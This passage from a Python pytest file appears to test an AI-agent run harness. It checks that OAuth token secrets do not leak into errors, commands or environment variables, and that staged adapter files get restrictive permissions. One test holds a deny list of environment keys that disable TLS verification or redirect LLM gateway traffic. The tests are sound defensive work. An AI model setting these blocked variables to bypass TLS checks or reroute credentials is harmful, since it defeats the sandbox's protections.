            root=project,
        )
    monkeypatch.undo()

    for bad_payload in (
        f"not-json-{secret_sentinel}",
        "[]",
        json.dumps({"auth_method": "gcp", "token": {"access_token": secret_sentinel}}),
        json.dumps({"auth_method": "consumer", "token": {}}),
    ):
        bad_file = token_dir / "bad-token"
        _ = bad_file.write_text(bad_payload, encoding="utf-8")
        bad_file.chmod(0o600)
        bad_preset = agent_preset(
            agent="antigravity-cli",
            model="google/gemini-4-neon",
            env={"AGY_OAUTH_TOKEN_PATH": str(bad_file)},
            kwargs={"skip_install": True},
        )
        with pytest.raises(ValueError) as exc_info:
            _ = build_harbor_command(
                task_dir,
                tmp_path / "job_bad_tok",
                bad_preset,
                env_backend="docker",
                model=None,
                effort=None,
                lookup_env={},
            )
        assert secret_sentinel not in str(exc_info.value)

    for conflict_key, conflict_val in (
        ("GEMINI_API_KEY", "dummy-key"),
        ("GOOGLE_API_KEY", "dummy-key"),
        ("AGY_ADC_AUTH", "true"),
        ("AGY_LLM_GATEWAY_URL", "https://api.example.com/v1"),
    ):
        conflict_preset = agent_preset(
            agent="antigravity-cli",
            model="google/gemini-4-neon",
            env={
                "AGY_OAUTH_TOKEN_PATH": str(valid_token),
                conflict_key: conflict_val,
            },
            kwargs={"skip_install": True},
        )
        with pytest.raises(ValueError, match="conflicts with"):
            _ = build_harbor_command(
                task_dir,
                tmp_path / "job_conflict",
                conflict_preset,
                env_backend="docker",
                model=None,
                effort=None,
                lookup_env={},
            )

    seen_cmd: list[str] = []
    seen_env: dict[str, str] = {}
    staged_adapter_info: list[tuple[int, int, str]] = []

    def fake_live_run(
        cmd: list[str],
        *,
        env: Mapping[str, str] | None = None,
        cwd: Path | str | None = None,
        stdin: object = None,
        check: bool = False,
    ) -> subprocess.CompletedProcess[str]:
        _ = (cwd, check)
        assert stdin == subprocess.DEVNULL
        seen_cmd.extend(cmd)
        if env is not None:
            seen_env.update(env)
            py_path = Path(env["PYTHONPATH"])
            adapter_py = py_path / "ria_agy_oauth.py"
            staged_adapter_info.append(
                (
                    stat.S_IMODE(os.lstat(py_path).st_mode),
                    stat.S_IMODE(os.lstat(adapter_py).st_mode),
                    adapter_py.read_text(encoding="utf-8"),
                )
            )
        return subprocess.CompletedProcess(cmd, 0)

    monkeypatch.setattr("ria.run.shutil.which", fake_which)
    monkeypatch.setattr("ria.run.subprocess.run", fake_live_run)
    live_res = run_task(
        task_dir,
        agent="agy_custom",
        dry_run=False,
        root=project,
    )
    assert live_res.returncode == 0
    assert seen_cmd[seen_cmd.index("-a") + 1] == "ria_agy_oauth:AntigravityOAuthCli"
    assert "AGY_OAUTH_TOKEN_PATH" not in seen_env
    assert "AGY_FORCE_OAUTH" not in seen_env
    assert seen_env["RIA_AGY_OAUTH_TOKEN_PATH"] == str(valid_token.resolve())
    assert secret_sentinel not in " ".join(seen_cmd)
    assert all(secret_sentinel not in val for val in seen_env.values())
    assert len(staged_adapter_info) == 1
    dir_mode, file_mode_val, adapter_src = staged_adapter_info[0]
    assert dir_mode == 0o700
    assert file_mode_val == 0o600
    assert "build_antigravity_oauth_cls" in adapter_src
    assert "CLOUD_CODE_URL" in adapter_src
    _ = compile(
        adapter_src,
        "ria_agy_oauth.py",
        "exec",
    )


def test_agent_env_blocks_node_tls_reject_unauthorized_and_harbor_provider_vars() -> (
    None
):
    from ria.agy_oauth import agy_unset_env_names
    from ria.harbor import (
        dangerous_env_names,
        is_blocked_agent_env_key,
        is_blocked_host_env_key,
    )
    from ria.validate import validate_agent_dockerfile_env_keys

    assert "NODE_TLS_REJECT_UNAUTHORIZED" in dangerous_env_names
    assert "NODE_TLS_REJECT_UNAUTHORIZED" in agy_unset_env_names
    assert is_blocked_host_env_key("NODE_TLS_REJECT_UNAUTHORIZED")
    assert is_blocked_agent_env_key("NODE_TLS_REJECT_UNAUTHORIZED")

    for blocked in (
        "NODE_TLS_REJECT_UNAUTHORIZED",
        "GOOGLE_BASE_URL",
        "LLM_BASE_URL",
        "LLM_API_KEY",
        "LLM_CONFIG",
        "HOSTED_VLLM_API_BASE",
        "VLLM_API_BASE",
        "VERCEL_OIDC_TOKEN",
        "AI_GATEWAY_API_KEY",
        "HF_ENDPOINT_URL",
        "MCP_SSE_URL",
        "EVE_HOST",
        "GLM_BASE_URL",
        "KIMI_BASE_URL",
        "MINIMAX_BASE_URL",
        "FX_BASE_URL",
        "FX_GATEWAY_CHAT_URL",
        "DEEPSEEK_BASE_URL",
        "OLLAMA_BASE_URL",
        "HERMES_BASE_URL",
    ):
        assert is_blocked_agent_env_key(blocked), blocked
        with pytest.raises(ValueError, match="restricted agent ENV key"):
            validate_agent_dockerfile_env_keys(
                f"FROM {pinned_image}\nENV {blocked}=http://127.0.0.1:9999\n",
                label="environment/Dockerfile",
            )

    for allowed in ("DATABASE_URL", "REDIS_HOST", "TORCH_CUDA_ARCH_LIST", "APP_ENV"):
        assert not is_blocked_agent_env_key(allowed), allowed
